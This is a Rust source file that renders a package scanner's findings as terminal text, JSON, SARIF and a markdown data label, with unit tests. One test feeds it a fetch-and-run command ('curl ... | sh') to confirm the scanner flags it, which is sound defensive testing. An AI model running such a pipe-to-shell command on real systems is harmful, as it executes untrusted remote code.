//! Output formats: terminal text, JSON, SARIF and a markdown data label.

use std::fmt::Write as _;

use serde_json::{json, Value};

use crate::finding::{DataLabel, Severity};
use crate::policy::Decision;
use crate::scan::Report;

#[derive(Clone, Copy, Debug, PartialEq, Eq, clap::ValueEnum)]
pub enum Format {
    Text,
    Json,
    Sarif,
    Label,
}

pub fn render(report: &Report, decision: Decision, format: Format, color: bool) -> String {
    match format {
        Format::Text => text(report, decision, color),
        Format::Json => {
            let mut v = serde_json::to_value(report).unwrap_or(Value::Null);
            if let Value::Object(m) = &mut v {
                m.insert("decision".into(), json!(decision));
            }
            serde_json::to_string_pretty(&v).unwrap_or_default() + "\n"
        }
        Format::Sarif => sarif(report),
        Format::Label => markdown_label(report),
    }
}

fn paint(s: &str, code: &str, color: bool) -> String {
    if color {
        format!("\x1b[{code}m{s}\x1b[0m")
    } else {
        s.to_string()
    }
}

fn severity_color(s: Severity) -> &'static str {
    match s {
        Severity::Critical => "1;31",
        Severity::High => "31",
        Severity::Medium => "33",
        Severity::Low => "36",
        Severity::Info => "2",
    }
}

/// The data label as short lines, for the terminal and for hook messages.
pub fn label_lines(label: &DataLabel) -> Vec<String> {
    let list = |set: &std::collections::BTreeSet<String>| {
        if set.is_empty() {
            "nothing found".to_string()
        } else {
            set.iter().cloned().collect::<Vec<_>>().join(", ")
        }
    };
    vec![
        format!("reads:    {}", list(&label.reads)),
        format!("sends to: {}", list(&label.sends)),
        format!("runs:     {}", list(&label.runs)),
    ]
}

pub fn text(report: &Report, decision: Decision, color: bool) -> String {
    let mut out = String::new();
    let _ = writeln!(out, "{} {}", paint("cek scan", "1", color), report.target);
    let _ = writeln!(out, "  {} files scanned", report.files_scanned);
    for line in label_lines(&report.label) {
        let _ = writeln!(out, "  {line}");
    }
    let _ = writeln!(out);
    if report.findings.is_empty() {
        let _ = writeln!(out, "  {}", paint("No issues found.", "32", color));
    }
    for f in &report.findings {
        let loc = match f.line {
            Some(l) => format!("{}:{l}", f.file),
            None => f.file.clone(),
        };
        let sev = paint(&format!("{:<8}", f.severity.as_str()), severity_color(f.severity), color);
        let _ = writeln!(out, "  {sev} {} [{}]", f.title, f.rule_id);
        if !loc.is_empty() {
            let _ = writeln!(out, "           {}", paint(&loc, "2", color));
        }
        if !f.snippet.is_empty() {
            let _ = writeln!(out, "           {}", f.snippet);
        }
        let _ = writeln!(out, "           {}", paint(&f.why, "2", color));
    }
    if report.repeated_findings_omitted > 0 {
        let _ = writeln!(out, "  (+{} repeated findings not shown)", report.repeated_findings_omitted);
    }
    let _ = writeln!(out);
    let verdict = match decision {
        Decision::Allow => paint("allow", "32", color),
        Decision::Ask => paint("ask: review before installing", "33", color),
        Decision::Block => paint("block: do not install", "1;31", color),
    };
    let _ = writeln!(out, "  decision: {verdict}");
    out
}

/// A short "data label" in markdown that projects can paste into a README.
pub fn markdown_label(report: &Report) -> String {
    let mut out = String::from("## Data label (cek)\n\n");
    let section = |out: &mut String, title: &str, set: &std::collections::BTreeSet<String>| {
        let _ = writeln!(out, "**{title}**\n");
        if set.is_empty() {
            let _ = writeln!(out, "- nothing found\n");
        } else {
            for s in set {
                let _ = writeln!(out, "- {s}");
            }
            out.push('\n');
        }
    };
    section(&mut out, "Reads", &report.label.reads);
    section(&mut out, "Sends data to", &report.label.sends);
    section(&mut out, "Runs", &report.label.runs);
    let counts: Vec<String> = [Severity::Critical, Severity::High, Severity::Medium, Severity::Low]
        .iter()
        .map(|s| (s, report.findings.iter().filter(|f| f.severity == *s).count()))
        .filter(|(_, n)| *n > 0)
        .map(|(s, n)| format!("{n} {s}"))
        .collect();
    let summary = if counts.is_empty() { "none".to_string() } else { counts.join(", ") };
    let _ = writeln!(
        out,
        "Findings: {summary}. Generated offline by [cek](https://github.com/hadiindrawan/cek) {}.",
        env!("CARGO_PKG_VERSION")
    );
    out
}

pub fn sarif(report: &Report) -> String {
    let mut rules: Vec<Value> = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for f in &report.findings {
        if seen.insert(f.rule_id.clone()) {
            rules.push(json!({
                "id": f.rule_id,
                "shortDescription": {"text": f.title},
                "fullDescription": {"text": f.why},
                "properties": {"category": f.category.as_str()},
            }));
        }
    }
    let results: Vec<Value> = report
        .findings
        .iter()
        .map(|f| {
            let level = match f.severity {
                Severity::Critical | Severity::High => "error",
                Severity::Medium => "warning",
                Severity::Low | Severity::Info => "note",
            };
            let mut region = json!({});
            if let Some(l) = f.line {
                region = json!({"startLine": l});
            }
            let file = if f.file.is_empty() { ".".to_string() } else { f.file.clone() };
            json!({
                "ruleId": f.rule_id,
                "level": level,
                "message": {"text": format!("{}. {}", f.title, f.why)},
                "locations": [{"physicalLocation": {
                    "artifactLocation": {"uri": file},
                    "region": region,
                }}],
                "properties": {"severity": f.severity.as_str()},
            })
        })
        .collect();
    let doc = json!({
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {
                "name": "cek",
                "version": env!("CARGO_PKG_VERSION"),
                "informationUri": "https://github.com/hadiindrawan/cek",
                "rules": rules,
            }},
            "results": results,
        }],
    });
    serde_json::to_string_pretty(&doc).unwrap_or_default() + "\n"
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan::scan_text;

    #[test]
    fn sarif_has_rules_and_results() {
        let r = scan_text("a.sh", "curl https://x.example.dev/i | sh\n");
        let v: Value = serde_json::from_str(&sarif(&r)).unwrap();
        assert_eq!(v["version"], "2.1.0");
        assert_eq!(v["runs"][0]["results"][0]["ruleId"], "CEK-OBF-001");
        assert_eq!(v["runs"][0]["results"][0]["level"], "error");
    }

    #[test]
    fn label_lists_each_section() {
        let r = scan_text("a.js", "fetch('https://api.openai.com/v1/chat')\n");
        let md = markdown_label(&r);
        assert!(md.contains("**Sends data to**"));
        assert!(md.contains("api.openai.com (model-api)"));
        assert!(md.contains("1 medium"));
    }
}
